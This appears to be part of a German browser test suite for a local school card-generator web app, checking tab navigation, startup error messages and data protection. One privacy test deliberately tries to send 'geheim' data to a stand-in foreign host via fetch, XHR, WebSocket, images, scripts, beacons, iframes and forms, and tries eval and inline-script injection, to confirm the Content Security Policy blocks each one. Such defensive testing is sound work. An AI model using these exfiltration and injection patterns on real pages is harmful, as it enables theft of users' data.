    // ------------------------------------------------------------------------------------------

    test('Bedienung: Reiter per Klick und Pfeiltasten; Bereich aus der Adresse; Verweise im Text', async () => {
      const { context, page, fehler } = await oeffne({ hash: '#drucken' });
      const aktiv = () => page.evaluate(() => ({
        tab: document.body.dataset.tab,
        sichtbar: Array.from(document.querySelectorAll('main > section'), (s) => (s.hidden ? '' : s.id)).filter(Boolean),
        gewaehlt: Array.from(document.querySelectorAll('.reiter [role=tab]'), (r) => (r.getAttribute('aria-selected') === 'true' ? r.id : '')).filter(Boolean),
      }));
      assert.deepEqual(await aktiv(), { tab: 'drucken', sichtbar: ['tab-drucken'], gewaehlt: ['reiter-drucken'] });

      await page.click('#reiter-einzeln');
      assert.deepEqual(await aktiv(), { tab: 'einzeln', sichtbar: ['tab-einzeln'], gewaehlt: ['reiter-einzeln'] });
      assert.match(page.url(), /#einzeln$/);
      await page.keyboard.press('ArrowRight');
      assert.equal((await aktiv()).tab, 'liste');
      assert.equal(await page.evaluate(() => document.activeElement.id), 'reiter-liste');
      await page.keyboard.press('End');
      assert.equal((await aktiv()).tab, 'pruefen');
      await page.keyboard.press('ArrowRight');
      assert.equal((await aktiv()).tab, 'schluessel', 'nach dem letzten Reiter geht es vorn weiter');
      await page.keyboard.press('ArrowLeft');
      assert.equal((await aktiv()).tab, 'pruefen');

      await page.click('#reiter-einzeln');
      await page.click('#tab-einzeln [data-gehe-zu="liste"]');
      assert.equal((await aktiv()).tab, 'liste');
      await page.click('#schluessel-chip');
      assert.equal((await aktiv()).tab, 'schluessel');

      assert.equal(await page.locator('#startmeldung').count(), 0, 'die Meldung "startet nicht" ist verschwunden');
      assert.match(await page.innerText('#app-version'), /Version \d+\.\d+\.\d+/);
      assert.match(await page.innerText('.fuss'), /kein Angebot der BayernCloud Schule/);
      assert.deepEqual(fehler, []);
      await context.close();
    });

    test('Start ohne geschützte Adresse (z. B. http:// im Schulnetz): klare Meldung statt einer App, die nicht funktioniert', async () => {
      // 127.0.0.1 gilt immer als geschützt; die ungeschützte Lage wird deshalb für diesen Test vorgetäuscht.
      const { context, page } = await oeffne({
        warteAuf: 'gesperrt',
        vorher: (context) => context.addInitScript(() => Object.defineProperty(window, 'isSecureContext', { value: false })),
      });
      assert.ok(await page.isVisible('#startmeldung'));
      const text = await page.innerText('#startmeldung');
      assert.match(text, /nicht geschützt/);
      assert.match(text, /https:\/\//);
      assert.match(text, /Kartengenerator starten\.command/);
      // die Meldung verdeckt die Bedienelemente
      assert.equal(await page.evaluate(() => { const r = document.querySelector('#schluessel-neu').getBoundingClientRect(); return document.elementFromPoint(r.left + 5, r.top + 5)?.closest('#startmeldung') !== null; }), true);
      await context.close();
    });

    test('Start mit unvollständigem Ordner oder zu altem Browser: sofort eine passende Meldung (nicht die Anleitung für file://)', async () => {
      const meldung = async (stoerung) => {
        const context = await browser.newContext({ locale: 'de-DE' });
        waechter.beobachte(context);
        await stoerung(context);
        const page = await context.newPage();
        await page.goto(server.url);
        await page.waitForFunction(() => document.documentElement.dataset.start !== undefined, null, { timeout: 5000 });
        const lage = await page.evaluate(() => ({
          grund: document.documentElement.dataset.start, app: document.documentElement.dataset.app ?? '',
          sichtbar: getComputedStyle(document.querySelector('#startmeldung')).visibility, text: document.querySelector('#startmeldung').innerText,
        }));
        await context.close();
        return lage;
      };
      // 1. Ein Baustein fehlt auf dem Webserver (Ordner nicht vollständig kopiert)
      const fehlt = await meldung((context) => context.route('**/js/ui-liste.js', (route) => route.fulfill({ status: 404, contentType: 'text/plain', body: 'nicht gefunden' })));
      // 2. Ein Baustein lässt sich nicht ausführen – so sieht es aus, wenn ein Browser für die App zu alt ist
      const zuAlt = await meldung((context) => context.route('**/js/ui-druck.js', (route) => route.fulfill({ status: 200, contentType: 'text/javascript; charset=utf-8', body: 'export function init() { das versteht dieser Browser nicht ((( }' })));
      for (const lage of [fehlt, zuAlt]) {
        assert.deepEqual({ grund: lage.grund, app: lage.app, sichtbar: lage.sichtbar }, { grund: 'netz', app: '', sichtbar: 'visible' });
        assert.match(lage.text, /startet nicht/);
        assert.match(lage.text, /konnte nicht vollständig geladen werden/);
        assert.match(lage.text, /laden Sie die Seite neu/);
        assert.match(lage.text, /aktuellen Browser \(Safari, Chrome, Edge oder Firefox\)/);
        assert.match(lage.text, /Ordner webapp vermutlich nicht vollständig/);
        assert.ok(!/file:\/\/|Kartengenerator starten|Vermutlich wurde/.test(lage.text), 'die Anleitung für den Start als Datei gehört nicht hierher');
      }
    });

    test('Start im langsamen Netz: Solange die App noch lädt, erscheint keine Fehlermeldung – nach einer Viertelminute ohne Start aber schon', async () => {
      // 1. Ein Baustein braucht gut drei Sekunden (länger als jede übliche Ladezeit): keine Meldung, danach startet die App normal.
      const context = await browser.newContext({ locale: 'de-DE' });
      waechter.beobachte(context);
      let freigeben;
      const warten = new Promise((weiter) => { freigeben = weiter; });
      await context.route('**/js/main.js', async (route) => { await warten; await route.continue(); });
      const page = await context.newPage();
      await page.goto(server.url, { waitUntil: 'commit' });
      await page.waitForSelector('#startmeldung', { state: 'attached' });
      await page.waitForTimeout(3200);
      assert.deepEqual(await page.evaluate(() => ({ grund: document.documentElement.dataset.start ?? '', app: document.documentElement.dataset.app ?? '', sichtbar: getComputedStyle(document.querySelector('#startmeldung')).visibility })),
        { grund: '', app: '', sichtbar: 'hidden' }, 'während des Ladens bleibt die Meldung „startet nicht“ unsichtbar');
      freigeben();
      await page.waitForFunction(() => document.documentElement.dataset.app === 'bereit');
      assert.equal(await page.locator('#startmeldung').count(), 0);
      await context.close();

      // 2. Die Verbindung hängt ganz: Die Startwache meldet sich nach 15 Sekunden. (Die Uhr der Seite wird für den Test vorgestellt.)
      const haengt = await browser.newContext({ locale: 'de-DE' });
      waechter.beobachte(haengt);
      await haengt.route('**/js/main.js', () => { /* bleibt unbeantwortet */ });
      const seite = await haengt.newPage();
      await seite.clock.install();
      await seite.goto(server.url, { waitUntil: 'commit' });
      await seite.waitForSelector('#startmeldung', { state: 'attached' });
      await seite.clock.fastForward(14000);
      assert.equal(await seite.evaluate(() => document.documentElement.dataset.start ?? ''), '', 'nach 14 Sekunden noch nicht');
      await seite.clock.fastForward(1500);
      assert.equal(await seite.evaluate(() => document.documentElement.dataset.start ?? ''), 'netz');
      assert.equal(await seite.evaluate(() => getComputedStyle(document.querySelector('#startmeldung')).visibility), 'visible');
      await haengt.close();
    });

    // ------------------------------------------------------------------------------------------
    // G. Direkt als Datei geöffnet (file://)
    // ------------------------------------------------------------------------------------------

    test('Als Datei geöffnet (file://): Die App startet dort nicht – stattdessen erscheint sofort die Anleitung zum richtigen Start', async (t) => {
      const context = await browser.newContext({ locale: 'de-DE' });
      const page = await context.newPage();
      await page.goto(pathToFileURL(INDEX_DATEI).href);
      // Die Startwache (ein gewöhnliches Skript, das auch von file:// läuft) meldet sich sofort. Ohne sie käme die
      // Anleitung erst nach 20 Sekunden – die Frist von 5 Sekunden hier beweist also, dass die Startwache arbeitet.
      await page.waitForFunction(() => document.documentElement.dataset.app === 'bereit'
        || (document.querySelector('#startmeldung') && getComputedStyle(document.querySelector('#startmeldung')).visibility === 'visible'), null, { timeout: 5000 });
      const lage = await page.evaluate(() => ({
        gestartet: document.documentElement.dataset.app === 'bereit',
        grund: document.documentElement.dataset.start ?? '',
        geschuetzt: window.isSecureContext,
        verschluesselungDa: Boolean(globalThis.crypto && globalThis.crypto.subtle),
        anleitung: document.querySelector('#startmeldung')?.innerText ?? '',
      }));
      t.diagnostic(`${engineName}, file:// -> App gestartet: ${lage.gestartet ? 'ja' : 'nein'}; isSecureContext: ${lage.geschuetzt}; crypto.subtle vorhanden: ${lage.verschluesselungDa}`);
      if (lage.gestartet) {
        // Wenn sie startet, muss sie auch wirklich arbeiten: Schlüssel erzeugen und eine Karte bauen.
        await erzeugeSchluessel(page);
        await fuelleEinzelkarte(page, MAX);
        assert.equal(await page.locator('#einzel-vorschau .karte').count(), 1);
      } else {
        assert.equal(lage.grund, 'datei', 'die Startwache hat erkannt: als Datei geöffnet');
        assert.match(lage.anleitung, /startet nicht/);
        assert.match(lage.anleitung, /Diese Seite wurde direkt als Datei geöffnet/);
        assert.match(lage.anleitung, /file:\/\//);
        assert.match(lage.anleitung, /Kartengenerator starten\.command/);
        assert.match(lage.anleitung, /Kartengenerator starten\.bat/);
        assert.ok(!/Vermutlich|nicht vollständig geladen|neu laden/.test(lage.anleitung), 'nur der zutreffende Fall wird erklärt');
        // die Anleitung verdeckt die Bedienelemente, die ohne die App ohnehin nichts täten
        assert.equal(await page.evaluate(() => { const r = document.querySelector('#schluessel-neu').getBoundingClientRect(); return document.elementFromPoint(r.left + 5, r.top + 5)?.closest('#startmeldung') !== null; }), true);
      }
      // Das gemessene Ergebnis steht auch in der Anleitung (README.md): In beiden Engines startet die App als Datei
      // NICHT, obwohl der Browser dort verschlüsseln könnte – er lädt die Bausteine der App von file:// nicht.
      assert.equal(lage.gestartet, false, 'Messergebnis hat sich geändert – bitte README.md anpassen');
      assert.equal(lage.verschluesselungDa, true, 'Messergebnis hat sich geändert – bitte README.md anpassen');
      await context.close();
    });

    // ------------------------------------------------------------------------------------------
    // F. Nichts verlässt das Gerät
    // ------------------------------------------------------------------------------------------

    test('Datenschutz: Die Regeln der Seite blockieren jeden Versuch, etwas an einen fremden Server zu schicken', async () => {
      // Diese Seite wird absichtlich NICHT vom Netzwächter beobachtet: Der Test löst die fremden Anfragen ja selbst aus.
      // Ob etwas davon den Browser verlässt, zeigt die Fremdfalle; ob etwas beantwortet wurde, die Liste "antworten".
      const { context, page } = await oeffneApp(browser, { url: server.url });
      const antworten = [];
      context.on('response', (antwort) => { if (!antwort.url().startsWith(server.url)) antworten.push(antwort.url()); });
      const vorher = falle.gesehen.length;
      const ergebnis = await page.evaluate(async (fremd) => {
        const verstoesse = [];
        document.addEventListener('securitypolicyviolation', (e) => verstoesse.push(e.effectiveDirective || e.violatedDirective));
        const ziel = `https://${fremd}/sammeln?daten=geheim`;
        const versuche = {};
        const mitFrist = (p) => Promise.race([p, new Promise((r) => setTimeout(() => r('blockiert (keine Antwort)'), 1500))]);

        versuche.fetch = await mitFrist(fetch(ziel, { mode: 'no-cors', method: 'POST', body: 'geheim' }).then(() => 'DURCHGELASSEN', () => 'blockiert'));
        versuche.xhr = await mitFrist(new Promise((r) => { try { const x = new XMLHttpRequest(); x.onload = () => r('DURCHGELASSEN'); x.onerror = () => r('blockiert'); x.open('POST', ziel); x.send('geheim'); } catch { r('blockiert'); } }));
        versuche.websocket = await mitFrist(new Promise((r) => { try { const w = new WebSocket(`wss://${fremd}/`); w.onopen = () => r('DURCHGELASSEN'); w.onerror = () => r('blockiert'); } catch { r('blockiert'); } }));
        versuche.bild = await mitFrist(new Promise((r) => { const b = new Image(); b.onload = () => r('DURCHGELASSEN'); b.onerror = () => r('blockiert'); b.src = ziel; }));
        versuche.skript = await mitFrist(new Promise((r) => { const s = document.createElement('script'); s.onload = () => r('DURCHGELASSEN'); s.onerror = () => r('blockiert'); s.src = ziel; document.head.append(s); }));
        versuche.stil = await mitFrist(new Promise((r) => { const l = document.createElement('link'); l.rel = 'stylesheet'; l.onload = () => r('DURCHGELASSEN'); l.onerror = () => r('blockiert'); l.href = ziel; document.head.append(l); }));
        try { navigator.sendBeacon(ziel, 'geheim'); } catch { /* auch gut */ }
        const rahmen = document.createElement('iframe'); rahmen.src = ziel; document.body.append(rahmen);
        const formular = document.createElement('form'); formular.action = ziel; formular.method = 'post'; formular.target = '_self'; document.body.append(formular);
        try { formular.submit(); } catch { /* auch gut */ }
        // eingeschleuster Programmtext
        try { versuche.eval = (0, eval)('1 + 1') === 2 ? 'DURCHGELASSEN' : 'blockiert'; } catch { versuche.eval = 'blockiert'; }
        const inline = document.createElement('script'); inline.textContent = 'window.__eingeschleust = true'; document.head.append(inline);
        versuche.inlineSkript = window.__eingeschleust ? 'DURCHGELASSEN' : 'blockiert';
        const knopf = document.createElement('button'); knopf.setAttribute('onclick', 'window.__perAttribut = true'); document.body.append(knopf); knopf.click();
        versuche.ereignisAttribut = window.__perAttribut ? 'DURCHGELASSEN' : 'blockiert';
        await new Promise((r) => setTimeout(r, 800));
        return { versuche, verstoesse: [...new Set(verstoesse)].sort(), nochDa: location.href };
      }, FREMD);

      for (const [weg, ausgang] of Object.entries(ergebnis.versuche)) assert.match(ausgang, /^blockiert/, `Weg „${weg}“`);
      for (const regel of ['connect-src', 'img-src', 'script-src-elem', 'style-src-elem', 'frame-src', 'form-action']) {
        assert.ok(ergebnis.verstoesse.includes(regel), `Verstoß gegen ${regel} wurde gemeldet (gemeldet: ${ergebnis.verstoesse.join(', ')})`);
      }
      assert.ok(ergebnis.nochDa.startsWith(server.url), 'die Seite wurde nicht verlassen');
      assert.deepEqual(falle.gesehen.slice(vorher), [], 'an der Fremdfalle ist nichts angekommen');
      assert.deepEqual(antworten, [], 'keine fremde Anfrage wurde beantwortet');
      await context.close();
    });

    test('Datenschutz: Während des gesamten Testlaufs hat keine Anfrage 127.0.0.1 verlassen', async () => {
      // Gegenprobe zuerst: Bemerkt die Fremdfalle eine fremde Anfrage überhaupt? (Leere Seite ohne die Regeln der App.)
      const context = await browser.newContext();
      const page = await context.newPage();
      await page.goto('about:blank');
      const vorher = falle.gesehen.length;
      await page.evaluate((fremd) => fetch(`http://${fremd}/gegenprobe`, { mode: 'no-cors' }).catch(() => {}), FREMD);
      await page.waitForTimeout(300);
      const gegenprobe = falle.gesehen.slice(vorher);
      await context.close();
      assert.deepEqual(gegenprobe, [`GET http://${FREMD}/gegenprobe`], 'die Fremdfalle bemerkt fremde Anfragen dieses Browsers');
      falle.gesehen.splice(vorher, gegenprobe.length);

      assert.deepEqual(waechter.fremde(), [], 'keine Seite hat etwas anderes als die eigenen Dateien angefragt');
      assert.deepEqual(falle.gesehen, [], 'am Stellvertreter für fremde Adressen ist nichts angekommen');
      // Plausibilität: Es wurde wirklich mitgeschrieben, und zwar die eigenen Dateien der App.
      const lokale = new Set(waechter.lokale().map((url) => new URL(url).pathname));
      for (const pfad of ['/', '/js/main.js', '/js/bycs-karte.js', '/css/karte.css', '/vendor/qrcode-generator.js', '/vendor/jsQR.js']) {
        assert.ok(lokale.has(pfad), `mitgeschrieben: ${pfad}`);
      }
    });
  });
}
